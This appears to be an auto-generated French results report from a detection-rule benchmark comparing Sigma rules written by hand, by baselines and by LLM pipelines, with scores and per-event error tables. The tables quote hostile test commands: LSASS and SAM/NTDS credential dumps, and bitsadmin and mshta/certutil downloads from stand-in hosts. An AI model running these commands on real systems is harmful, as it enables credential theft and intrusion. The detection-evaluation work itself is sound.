# Résultats sur le lot test3

Fichier écrit par `python -m sigmaforge.final`.

## Comparaison des approches

| Approche | Règles valides | Précision | Rappel | F1 | Fausses alertes par règle |
|---|---|---|---|---|---|
| Règle SigmaHQ | 5/5 | 78% | 88% | 83% | 2.4 |
| Baseline V1 | 5/5 | 84% | 100% | 92% | 1.8 |
| Baseline adaptée | 5/5 | 94% | 100% | 97% | 0.6 |
| V2 LLM + RAG, premier essai | 15/15 | 70% | 66% | 68% | 2.7 |
| V2 LLM + RAG | 15/15 | 72% | 81% | 76% | 3.1 |
| V2 adaptation, premier essai | 15/15 | 79% | 84% | 81% | 2.2 |
| V2 adaptation | 15/15 | 73% | 97% | 83% | 3.5 |
| V3 LLM + RAG, premier essai | 12/15 | 92% | 37% | 53% | 0.3 |
| V3 LLM + RAG | 15/15 | 93% | 76% | 84% | 0.5 |
| V3 adaptation, premier essai | 15/15 | 78% | 88% | 83% | 2.4 |
| V3 adaptation | 15/15 | 87% | 90% | 89% | 1.3 |
| V3 adaptation, consignes en anglais, premier essai | 15/15 | 78% | 88% | 83% | 2.4 |
| V3 adaptation, consignes en anglais | 15/15 | 87% | 96% | 91% | 1.5 |
| V3 adaptation (mimo), premier essai | 15/15 | 78% | 88% | 83% | 2.4 |
| V3 adaptation (mimo) | 15/15 | 83% | 93% | 87% | 1.9 |
| V3 adaptation (qwen2.5), premier essai | 15/15 | 78% | 88% | 83% | 2.4 |
| V3 adaptation (qwen2.5) | 15/15 | 82% | 96% | 89% | 2.0 |
| V2 sélection | 5/5 | 74% | 98% | 84% | 3.4 |
| V3 sélection, consignes en français | 5/5 | 96% | 90% | 93% | 0.4 |
| V3 sélection (méthode principale) | 5/5 | 92% | 92% | 92% | 0.8 |

## Couverture ATT&CK

Part des attaques détectées, par technique.

| Technique | Scénario | Règle SigmaHQ | Baseline V1 | Baseline adaptée | V2 LLM + RAG, premier essai | V2 LLM + RAG | V2 adaptation, premier essai | V2 adaptation | V3 LLM + RAG, premier essai | V3 LLM + RAG | V3 adaptation, premier essai | V3 adaptation | V3 adaptation, consignes en anglais, premier essai | V3 adaptation, consignes en anglais | V3 adaptation (mimo), premier essai | V3 adaptation (mimo) | V3 adaptation (qwen2.5), premier essai | V3 adaptation (qwen2.5) | V2 sélection | V3 sélection, consignes en français | V3 sélection (méthode principale) |
|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
| T1003.001 | Copie de la mémoire de LSASS par comsvcs | 100% | 100% | 100% | 0% | 57% | 100% | 100% | 43% | 87% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 100% |
| T1003.002 | Copie de la base SAM par reg.exe | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 33% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 100% |
| T1003.003 | Copie de la base NTDS par ntdsutil | 100% | 100% | 100% | 77% | 77% | 100% | 100% | 37% | 37% | 100% | 100% | 100% | 100% | 100% | 100% | 100% | 90% | 100% | 100% | 100% |
| T1197 | Téléchargement par bitsadmin | 100% | 100% | 100% | 63% | 80% | 100% | 90% | 27% | 77% | 100% | 83% | 100% | 90% | 100% | 93% | 100% | 100% | 90% | 70% | 80% |
| T1218.005 | Exécution de script par mshta | 33% | 100% | 100% | 93% | 93% | 11% | 93% | 48% | 81% | 33% | 67% | 33% | 89% | 33% | 67% | 33% | 89% | 100% | 78% | 78% |

## Erreurs

Nombre de règles qui se trompent sur chaque événement.

| Événement | Erreur | Commande | Règle SigmaHQ | Baseline V1 | Baseline adaptée | V2 LLM + RAG, premier essai | V2 LLM + RAG | V2 adaptation, premier essai | V2 adaptation | V3 LLM + RAG, premier essai | V3 LLM + RAG | V3 adaptation, premier essai | V3 adaptation | V3 adaptation, consignes en anglais, premier essai | V3 adaptation, consignes en anglais | V3 adaptation (mimo), premier essai | V3 adaptation (mimo) | V3 adaptation (qwen2.5), premier essai | V3 adaptation (qwen2.5) | V2 sélection | V3 sélection, consignes en français | V3 sélection (méthode principale) |
|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
| t1003_001_lsass-test3-a1 | attaque ratée | `rundll32.exe comsvcs.dll, MiniDump 1148 C:\Users\Public\Videos\v.bin full` | 0/1 | 0/1 | 0/1 | 3/3 | 1/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-a2 | attaque ratée | `"C:\Windows\system32\rundll32.exe" C:\Windows\system32\comsvcs.dll,MiniDump 540 C:\Windows\System32\spool\drivers\color\c.dat full` | 0/1 | 0/1 | 0/1 | 3/3 | 1/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-a3 | attaque ratée | `svchelp.exe C:\Windows\System32\comsvcs.dll,#24 912 C:\Windows\Temp\kb.tmp full` | 0/1 | 0/1 | 0/1 | 3/3 | 2/3 | 0/3 | 0/3 | 3/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-a4 | attaque ratée | `C:\ProgramData\Contoso\upd.exe comsvcs.dll MiniDump 868 C:\ProgramData\Contoso\upd.log full` | 0/1 | 0/1 | 0/1 | 3/3 | 1/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-a5 | attaque ratée | `RunDll32.exe "C:\Windows\System32\COMSVCS.DLL",MiniDump 1260 "D:\Backup\lsa_1260.dmp" full` | 0/1 | 0/1 | 0/1 | 3/3 | 1/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-a6 | attaque ratée | `rundll32.exe C:\Windows\System32\comsvcs.dll,#24 776 \\sauvegarde.corp.local.example.net\drop$\l.bin full` | 0/1 | 0/1 | 0/1 | 3/3 | 2/3 | 0/3 | 0/3 | 3/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-a7 | attaque ratée | `rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 1316 C:\Windows\System32\LogFiles\WMI\w.etl full` | 0/1 | 0/1 | 0/1 | 3/3 | 1/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-a8 | attaque ratée | `"rundll32.exe" "comsvcs.dll",MiniDump 1004 "C:\Users\k.benjelloun\AppData\Local\CrashDumps\app_crash.dmp" full` | 0/1 | 0/1 | 0/1 | 3/3 | 1/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-a9 | attaque ratée | `rundll32.exe C:\Windows\System32\comsvcs.dll,MiniDump 692 C:\Windows\CCM\Logs\ccmlsa.log full` | 0/1 | 0/1 | 0/1 | 3/3 | 1/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-a10 | attaque ratée | `RUNDLL32.EXE COMSVCS.DLL,#24 820 \\deploy01\apps\logs\r.tmp full` | 0/1 | 0/1 | 0/1 | 3/3 | 2/3 | 0/3 | 0/3 | 3/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-n3 | fausse alerte | `rundll32.exe C:\Windows\System32\url.dll,FileProtocolHandler \\srv-apps.corp.local\docs\guide.pdf` | 0/1 | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-n4 | fausse alerte | `rundll32.exe C:\Windows\System32\pnpclean.dll,RunDLL_PnpClean /DRIVERS /MAXCLEAN` | 0/1 | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-n5 | fausse alerte | `rundll32.exe C:\Windows\System32\setupapi.dll,InstallHinfSection DefaultInstall 132 "C:\Program Files\Contoso\Support\drv.inf"` | 0/1 | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-n6 | fausse alerte | `rundll32.exe C:\Windows\System32\mshtml.dll,PrintHTML "C:\Users\l.fassi\Documents\devis.html"` | 0/1 | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-n7 | fausse alerte | `rundll32.exe C:\Windows\System32\powrprof.dll,SetSuspendState 0,1,0` | 0/1 | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-n8 | fausse alerte | `rundll32.exe C:\Windows\System32\shell32.dll,SHHelpShortcuts_RunDLL FontsFolder` | 0/1 | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-n9 | fausse alerte | `rundll32.exe cryptext.dll,CryptExtOpenCER C:\Users\helpdesk01\Desktop\corp-ca.cer` | 0/1 | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_001_lsass-test3-n10 | fausse alerte | `rundll32.exe "C:\Program Files\Contoso Backup\cbhelper.dll",RegisterSnapshotProvider` | 0/1 | 0/1 | 0/1 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-a1 | attaque ratée | `reg.exe save HKLM\SAM C:\Users\Public\Pictures\p.hiv /y` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-a2 | attaque ratée | `reg.exe SAVE "HKLM\SECURITY" "C:\Windows\System32\spool\drivers\color\sec.dat"` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-a3 | attaque ratée | `regsvc.exe save hklm\sam C:\Windows\Temp\rs.tmp /y` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-a4 | attaque ratée | `C:\ProgramData\Contoso\cfg.exe export HKLM\SECURITY C:\ProgramData\Contoso\cfg.reg` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-a5 | attaque ratée | `reg.exe save HKLM\SAM \\sauvegarde.corp.local.example.net\in\sam.hiv /y` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-a6 | attaque ratée | `REG SAVE HKLM\SECURITY C:\Windows\Temp\KB5034441.log /y` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-a7 | attaque ratée | `reg.exe save HKLM\SECURITY .\sec.tmp` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-a8 | attaque ratée | `reg  SAVE HKEY_LOCAL_MACHINE\SECURITY "C:\Users\i.chraibi\AppData\Local\Temp\s e.bin" /y` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-a9 | attaque ratée | `reg.exe save HKLM\SYSTEM C:\Windows\CCM\Logs\sysstate.log` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-a10 | attaque ratée | `reg.exe SAVE HKLM\sam C:\Users\Public\Documents\desktop.ini.bak /y` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-n3 | fausse alerte | `reg.exe export HKCU\Software\Microsoft\Office\16.0\Outlook\Profiles C:\Users\n.zahra\Documents\outlook_profiles.reg /y` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_002_sam-test3-n8 | fausse alerte | `reg.exe export HKLM\SYSTEM\CurrentControlSet\Services\Contoso\Parameters E:\Sauvegardes\params.reg /y` | 1/1 | 0/1 | 0/1 | 3/3 | 1/3 | 3/3 | 3/3 | 0/3 | 1/3 | 3/3 | 0/3 | 3/3 | 1/3 | 3/3 | 0/3 | 3/3 | 2/3 | 1/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-a1 | attaque ratée | `ntdsutil.exe "ac i ntds" "ifm" "create full C:\Users\Public\Music\m" quit quit` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 0/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-a2 | attaque ratée | `ntdsutil.exe "activate instance ntds" "ifm" "create sysvol full C:\Windows\System32\spool\drivers\color\i" quit quit` | 0/1 | 0/1 | 0/1 | 1/3 | 1/3 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 0/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-a3 | attaque ratée | `dbtool.exe "ac i ntds" ifm "create full C:\ProgramData\dbt" q q` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-a4 | attaque ratée | `C:\ProgramData\Contoso\inv.exe "activate instance ntds" ifm "create full C:\ProgramData\Contoso\i" quit quit` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 0/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-a5 | attaque ratée | `ntdsutil.exe "ac i ntds" "ifm" "create full \\sauvegarde.corp.local.example.net\ifm$\dc01" q q` | 0/1 | 0/1 | 0/1 | 1/3 | 1/3 | 0/3 | 0/3 | 2/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-a6 | attaque ratée | `NTDSUTIL "AC I NTDS" "IFM" "CREATE FULL C:\Users\Public\Documents\IFM\DC-Paris" Q Q` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-a7 | attaque ratée | `ntdsutil "ac i ntds" "ifm" "create full C:\inetpub\wwwroot\ifm" q q` | 0/1 | 0/1 | 0/1 | 1/3 | 1/3 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-a8 | attaque ratée | `ntdsutil "ac i ntds" "ifm" "create sysvol rodc C:\Windows\Registration\r" q q` | 0/1 | 0/1 | 0/1 | 1/3 | 1/3 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-a9 | attaque ratée | `ntdsutil.exe "ac i ntds" "ifm" "cr fu C:\Windows\CCM\Logs\ifm" q q` | 0/1 | 0/1 | 0/1 | 3/3 | 3/3 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-a10 | attaque ratée | `ntdsutil "activate instance ntds" "ifm" "create full C:\Users\svc_deploy\AppData\Local\Temp\x" q q` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-n1 | fausse alerte | `ntdsutil "ac i ntds" "ifm" "create full D:\IFM\DC-Casa" q q` | 1/1 | 0/1 | 0/1 | 2/3 | 2/3 | 3/3 | 3/3 | 0/3 | 0/3 | 3/3 | 2/3 | 3/3 | 1/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-n2 | fausse alerte | `ntdsutil.exe "activate instance ntds" ifm "create sysvol full E:\IFM\DC-Rabat" quit quit` | 1/1 | 1/1 | 0/1 | 2/3 | 2/3 | 3/3 | 3/3 | 0/3 | 0/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 2/3 | 1/1 | 1/1 | 1/1 |
| t1003_003_ntds-test3-n3 | fausse alerte | `ntdsutil.exe "activate instance ntds" "semantic database analysis" "verbose on" "go" quit quit` | 1/1 | 1/1 | 1/1 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 0/3 | 3/3 | 1/3 | 3/3 | 0/3 | 3/3 | 2/3 | 3/3 | 2/3 | 1/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-n4 | fausse alerte | `ntdsutil.exe "activate instance ntds" "files" "info" "integrity" q q` | 1/1 | 1/1 | 1/1 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 0/3 | 3/3 | 1/3 | 3/3 | 0/3 | 3/3 | 0/3 | 3/3 | 0/3 | 1/1 | 0/1 | 0/1 |
| t1003_003_ntds-test3-n9 | fausse alerte | `ntdsutil.exe "ac i ntds" "ifm" "create sysvol rodc D:\IFM\RODC-Agadir" q q` | 1/1 | 0/1 | 0/1 | 2/3 | 2/3 | 3/3 | 3/3 | 0/3 | 0/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 | 1/1 | 1/1 |
| t1197_bitsadmin-test3-a1 | attaque ratée | `bitsadmin /transfer dl /download /priority normal http://192.0.2.88/tools/pv.exe C:\Users\Public\Videos\pv.exe` | 0/1 | 0/1 | 0/1 | 1/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1197_bitsadmin-test3-a2 | attaque ratée | `bitsadmin.exe /addfile j2 https://dl.static-cdn.example.net/v/r.dll C:\ProgramData\Microsoft\Crypto\r.dll` | 0/1 | 0/1 | 0/1 | 2/3 | 0/3 | 0/3 | 0/3 | 3/3 | 3/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1197_bitsadmin-test3-a3 | attaque ratée | `transfer.exe /transfer x /download /priority foreground https://198.51.100.60/b/h.dll C:\Users\Public\h.dll` | 0/1 | 0/1 | 0/1 | 1/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1197_bitsadmin-test3-a4 | attaque ratée | `C:\ProgramData\Contoso\sync.exe /transfer sync /download http://updates.contoso.local.example.com/agent/cfg.exe C:\ProgramData\Contoso\cfg.exe` | 0/1 | 0/1 | 0/1 | 1/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 1/1 | 0/1 |
| t1197_bitsadmin-test3-a5 | attaque ratée | `bitsadmin /transfer WUpatch /download /priority low https://download.microsoft.com.example.net/dl/KB5034442.exe C:\Windows\Temp\KB5034442.exe` | 0/1 | 0/1 | 0/1 | 1/3 | 1/3 | 0/3 | 0/3 | 2/3 | 1/3 | 0/3 | 1/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 1/1 | 1/1 |
| t1197_bitsadmin-test3-a6 | attaque ratée | `BITSADMIN /TRANSFER j /DOWNLOAD /PRIORITY HIGH HTTPS://203.0.113.200:8443/a C:\Users\r.idrissi\AppData\Roaming\Microsoft\a.exe` | 0/1 | 0/1 | 0/1 | 1/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1197_bitsadmin-test3-a7 | attaque ratée | `bitsadmin /rawreturn /transfer "Windows Update" /download /priority normal https://cdn-sync.example.org/w/k.bin "C:\Users\Public\Documents\k.bin"` | 0/1 | 0/1 | 0/1 | 1/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1197_bitsadmin-test3-a8 | attaque ratée | `bitsadmin.exe /transfer d /download http://updates-corp.example/s/x.exe C:\Windows\Tasks\x.exe` | 0/1 | 0/1 | 0/1 | 1/3 | 2/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1197_bitsadmin-test3-a9 | attaque ratée | `bitsadmin /transfer pfix /download http://deploy.corp.local.example.org/pkg/printer_fix.exe C:\Windows\Temp\printer_fix.exe` | 0/1 | 0/1 | 0/1 | 1/3 | 3/3 | 0/3 | 3/3 | 3/3 | 3/3 | 0/3 | 3/3 | 0/3 | 1/3 | 0/3 | 2/3 | 0/3 | 0/3 | 1/1 | 1/1 | 1/1 |
| t1197_bitsadmin-test3-a10 | attaque ratée | `bitsadmin /transfer q2 /download /priority high https://198.51.100.9/img/logo.png C:\Users\Public\Pictures\logo.exe` | 0/1 | 0/1 | 0/1 | 1/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1197_bitsadmin-test3-n1 | fausse alerte | `bitsadmin /transfer fixes /download /priority normal https://download.microsoft.com/download/c/d/windows10.0-kb5033375.msu C:\Windows\Temp\kb5033375.msu` | 1/1 | 1/1 | 0/1 | 2/3 | 2/3 | 3/3 | 3/3 | 1/3 | 1/3 | 3/3 | 2/3 | 3/3 | 1/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 | 0/1 | 0/1 |
| t1197_bitsadmin-test3-n3 | fausse alerte | `bitsadmin /transfer cfgsync /download /priority low https://updates.contoso.local/agent/policies.json "C:\ProgramData\Contoso Agent\policies.json"` | 1/1 | 1/1 | 0/1 | 2/3 | 1/3 | 3/3 | 0/3 | 0/3 | 0/3 | 3/3 | 0/3 | 3/3 | 3/3 | 3/3 | 2/3 | 3/3 | 3/3 | 0/1 | 0/1 | 1/1 |
| t1197_bitsadmin-test3-n4 | fausse alerte | `bitsadmin /transfer offcfg /download \\deploy01\apps\office\config.xml C:\Windows\Temp\config.xml` | 1/1 | 1/1 | 0/1 | 2/3 | 1/3 | 3/3 | 3/3 | 0/3 | 0/3 | 3/3 | 1/3 | 3/3 | 2/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 | 0/1 | 0/1 |
| t1197_bitsadmin-test3-n6 | fausse alerte | `bitsadmin /transfer cfg2 /download http://intranet.corp.local/soft/outils.cab C:\ProgramData\Contoso\outils.cab` | 1/1 | 1/1 | 0/1 | 2/3 | 3/3 | 3/3 | 3/3 | 1/3 | 2/3 | 3/3 | 2/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 | 0/1 | 1/1 |
| t1197_bitsadmin-test3-n9 | fausse alerte | `bitsadmin /transfer storeapp /download /priority low https://dl.delivery.mp.microsoft.com/filestreamingservice/files/4a1f/pkg.appx C:\Windows\Temp\pkg.appx` | 1/1 | 1/1 | 1/1 | 2/3 | 2/3 | 3/3 | 3/3 | 1/3 | 2/3 | 3/3 | 2/3 | 3/3 | 2/3 | 3/3 | 3/3 | 3/3 | 3/3 | 1/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-a1 | attaque ratée | `mshta.exe vbscript:Execute("CreateObject(""WScript.Shell"").Run ""cmd /c certutil -urlcache -f http://198.51.100.40/a C:\Users\Public\a.exe"",0:close")` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 3/3 | 1/3 | 1/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-a2 | attaque ratée | `mshta https://203.0.113.150/doc/guide.hta` | 0/1 | 0/1 | 0/1 | 0/3 | 0/3 | 3/3 | 0/3 | 2/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-a3 | attaque ratée | `htaview.exe C:\Users\k.rhazi\AppData\Local\Temp\notice.hta` | 1/1 | 0/1 | 0/1 | 0/3 | 0/3 | 3/3 | 0/3 | 0/3 | 0/3 | 3/3 | 3/3 | 3/3 | 0/3 | 3/3 | 1/3 | 3/3 | 0/3 | 0/1 | 0/1 | 0/1 |
| t1218_005_mshta-test3-a4 | attaque ratée | `C:\ProgramData\Contoso\helper.exe "javascript:new ActiveXObject('WScript.Shell').Run('cmd /c net user > C:\\ProgramData\\Contoso\\u.txt',0);close()"` | 1/1 | 0/1 | 0/1 | 0/3 | 0/3 | 0/3 | 0/3 | 2/3 | 0/3 | 3/3 | 0/3 | 3/3 | 0/3 | 3/3 | 2/3 | 3/3 | 0/3 | 0/1 | 0/1 | 0/1 |
